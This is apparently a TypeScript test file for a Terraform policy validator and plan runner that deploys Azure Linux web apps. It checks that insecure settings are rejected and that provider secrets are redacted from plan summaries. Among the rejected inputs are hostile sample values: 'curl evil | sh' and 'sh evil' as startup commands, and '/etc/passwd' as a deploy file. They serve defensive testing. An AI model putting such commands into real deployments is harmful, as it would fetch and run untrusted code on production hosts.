import test from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, writeFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { validateConfig, fullConfig } from "../server/policy.js";
import { plan } from "../server/terraform.js";
import type { TerraformConfig, Credentials } from "../server/contracts.js";

const credentials: Credentials = {
  tenantId: "11111111-1111-4111-8111-111111111111",
  subscriptionId: "22222222-2222-4222-8222-222222222222",
  clientId: "33333333-3333-4333-8333-333333333333",
  clientSecret: "test-only-placeholder",
  resourceGroup: "pilot-rg",
};
function config(runtime = "node"): TerraformConfig {
  return {
    resource: {
      azurerm_service_plan: {
        plan_demo: {
          name: "demo-plan",
          resource_group_name: "pilot-rg",
          location: "westeurope",
          os_type: "Linux",
          sku_name: "B1",
          worker_count: 1,
        },
      },
      azurerm_linux_web_app: {
        web_demo: {
          name: "demo-web",
          resource_group_name: "pilot-rg",
          location: "westeurope",
          service_plan_id: "${azurerm_service_plan.plan_demo.id}",
          https_only: true,
          public_network_access_enabled: true,
          ftp_publish_basic_authentication_enabled: false,
          webdeploy_publish_basic_authentication_enabled: false,
          identity: { type: "SystemAssigned" },
          site_config: {
            always_on: true,
            ftps_state: "Disabled",
            minimum_tls_version: "1.2",
            scm_minimum_tls_version: "1.2",
            application_stack:
              runtime === "node"
                ? { node_version: "22-lts" }
                : { python_version: "3.12" },
          },
        },
      },
    },
  };
}
test("web app policy accepts approved runtimes and rejects insecure settings, references and database secrets", () => {
  for (const runtime of ["node", "python"])
    assert.deepEqual(
      validateConfig(config(runtime), credentials),
      config(runtime),
    );
  const mutations: Array<
    (app: Record<string, any>, service: Record<string, any>) => void
  > = [
    (app) => {
      app.https_only = false;
    },
    (app) => {
      app.ftp_publish_basic_authentication_enabled = true;
    },
    (app) => {
      app.webdeploy_publish_basic_authentication_enabled = true;
    },
    (app) => {
      app.site_config.minimum_tls_version = "1.0";
    },
    (app) => {
      app.site_config.scm_minimum_tls_version = "1.0";
    },
    (app) => {
      app.site_config.ftps_state = "AllAllowed";
    },
    (app) => {
      app.site_config.app_command_line = "curl evil | sh";
    },
    (app) => {
      app.site_config.remote_debugging_enabled = true;
    },
    (app) => {
      app.site_config.application_stack = { node_version: "18-lts" };
    },
    (app) => {
      app.site_config.application_stack.python_version = "3.12";
    },
    (app) => {
      app.identity.type = "SystemAssigned, UserAssigned";
    },
    (app) => {
      app.identity.identity_ids = ["other-identity"];
    },
    (app) => {
      app.client_certificate_enabled = false;
    },
    (app) => {
      app.zip_deploy_file = "/etc/passwd";
    },
    (app) => {
      app.service_plan_id =
        "/subscriptions/other/resourceGroups/other/providers/Microsoft.Web/serverFarms/other";
    },
    (app) => {
      app.service_plan_id = "${azurerm_service_plan.missing.id}";
    },
    (_app, service) => {
      service.location = "eastus";
    },
    (_app, service) => {
      service.resource_group_name = "other-rg";
    },
    (_app, service) => {
      service.sku_name = "P3v3";
    },
    (_app, service) => {
      service.worker_count = 2;
    },
    (_app, service) => {
      service.os_type = "Windows";
    },
    (app) => {
      app.app_settings = { DATABASE_PASSWORD: "secret" };
    },
    (app) => {
      app.app_settings = { DATABASE_HOST: "db.example.com" };
    },
  ];
  for (const mutate of mutations) {
    const value = config();
    mutate(
      value.resource.azurerm_linux_web_app!.web_demo!,
      value.resource.azurerm_service_plan!.plan_demo!,
    );
    assert.throws(() => validateConfig(value, credentials), /Terraform policy/);
  }
  const value = config(),
    app = value.resource.azurerm_linux_web_app!.web_demo!;
  app.app_settings = {
    DATABASE_HOST: "db.postgres.database.azure.com",
    DATABASE_NAME: "app_db",
    DATABASE_AUTH: "managed_identity",
  };
  assert.doesNotThrow(() => validateConfig(value, credentials));
  for (const hostname of [
    "localhost",
    "db.local",
    "db.internal",
    "127.0.0.1",
    "https://db.example.com",
    "db.example.com:5432",
    "${var.host}",
    "db.example.com\n",
  ]) {
    (app.app_settings as Record<string, string>).DATABASE_HOST = hostname;
    assert.throws(() => validateConfig(value, credentials), /Terraform policy/);
  }
  assert.ok(
    (fullConfig(config(), credentials.subscriptionId) as any).resource
      .azurerm_linux_web_app,
  );
});

function changes() {
  const value = config(),
    service = value.resource.azurerm_service_plan!.plan_demo!,
    app = value.resource.azurerm_linux_web_app!.web_demo!;
  const site = app.site_config as Record<string, unknown>;
  return [
    {
      address: "azurerm_service_plan.plan_demo",
      name: "plan_demo",
      type: "azurerm_service_plan",
      mode: "managed",
      provider_name: "registry.opentofu.org/hashicorp/azurerm",
      change: {
        actions: ["create"],
        before: null,
        after: service,
        after_unknown: { id: true },
      },
    },
    {
      address: "azurerm_linux_web_app.web_demo",
      name: "web_demo",
      type: "azurerm_linux_web_app",
      mode: "managed",
      provider_name: "registry.opentofu.org/hashicorp/azurerm",
      change: {
        actions: ["create"],
        before: null,
        after: {
          ...app,
          service_plan_id: null,
          site_config: [
            {
              ...site,
              remote_debugging_enabled: false,
              app_command_line: "",
              application_stack: [
                {
                  ...(site.application_stack as object),
                  python_version: "",
                  docker_registry_password: "",
                },
              ],
            },
          ],
          identity: [{ type: "SystemAssigned", identity_ids: [] }],
          app_settings: {},
          site_credential: [
            { name: "publishing-user", password: "PRIVATE_PROVIDER_SECRET" },
          ],
        },
        after_unknown: { service_plan_id: true },
      },
    },
  ];
}
test("runner validates web app plan blocks, computed service-plan references, security and redacted summaries", async () => {
  const directory = await mkdtemp(join(tmpdir(), "cloudstead-webapp-plan-"));
  const binary = join(directory, "mock-tofu"),
    previous = process.env.TERRAFORM_BIN;
  await writeFile(
    binary,
    `#!${process.execPath}\nconst fs=require('node:fs');const args=process.argv.slice(2);if(args[0]==='init')fs.writeFileSync('.terraform.lock.hcl','pinned');if(args[0]==='plan')fs.writeFileSync(args.find(x=>x.startsWith('-out=')).slice(5),'saved-plan');if(args[0]==='show')console.log(fs.readFileSync('plan-output.json','utf8'));`,
    { mode: 0o700 },
  );
  process.env.TERRAFORM_BIN = binary;
  try {
    let index = 0;
    async function execute(output: unknown) {
      await writeFile(
        join(directory, "plan-output.json"),
        JSON.stringify({ resource_changes: output }),
      );
      return plan({
        directory,
        runId: `web-${++index}`,
        credentials,
        config: config(),
      });
    }
    const result = await execute(changes());
    assert.equal(result.changes.length, 2);
    assert.equal(result.changes[0]!.after!.sku_name, "B1");
    assert.equal(result.changes[1]!.after!.runtime, "Node 22-lts");
    assert.equal(result.changes[1]!.after!.identity, "SystemAssigned");
    assert.equal(result.changes[1]!.after!.minimum_tls_version, "1.2");
    assert.ok(!JSON.stringify(result).includes("PRIVATE_PROVIDER_SECRET"));
    const mutations: Array<(app: any, service: any) => void> = [
      (app) => {
        app.after.https_only = false;
      },
      (app) => {
        app.after.webdeploy_publish_basic_authentication_enabled = true;
      },
      (app) => {
        app.after.site_config[0].minimum_tls_version = "1.0";
      },
      (app) => {
        app.after.site_config[0].scm_minimum_tls_version = "1.0";
      },
      (app) => {
        app.after.site_config[0].remote_debugging_enabled = true;
      },
      (app) => {
        app.after.site_config[0].app_command_line = "sh evil";
      },
      (app) => {
        app.after.identity[0].type = "UserAssigned";
      },
      (app) => {
        app.after.site_config[0].application_stack[0].python_version = "3.12";
      },
      (app) => {
        app.after.site_config = {};
      },
      (app) => {
        app.after.app_settings = { TOKEN: "secret" };
      },
      (app) => {
        delete app.after_unknown.service_plan_id;
      },
      (app) => {
        app.after.service_plan_id = "/subscriptions/other/plan";
      },
      (_app, service) => {
        service.after_unknown.id = false;
      },
      (_app, service) => {
        service.after.sku_name = "P3v3";
      },
      (_app, service) => {
        service.after.location = "eastus";
      },
    ];
    for (const mutate of mutations) {
      const output = changes();
      mutate(output[1]!.change, output[0]!.change);
      await assert.rejects(execute(output));
    }
    const known = changes();
    Object.assign(known[1]!.change.after, {
      service_plan_id: `/subscriptions/${credentials.subscriptionId}/resourceGroups/pilot-rg/providers/Microsoft.Web/serverFarms/demo-plan`,
    });
    known[1]!.change.after_unknown.service_plan_id = false;
    assert.equal((await execute(known)).changes.length, 2);
  } finally {
    if (previous === undefined) delete process.env.TERRAFORM_BIN;
    else process.env.TERRAFORM_BIN = previous;
    await rm(directory, { recursive: true, force: true });
  }
});
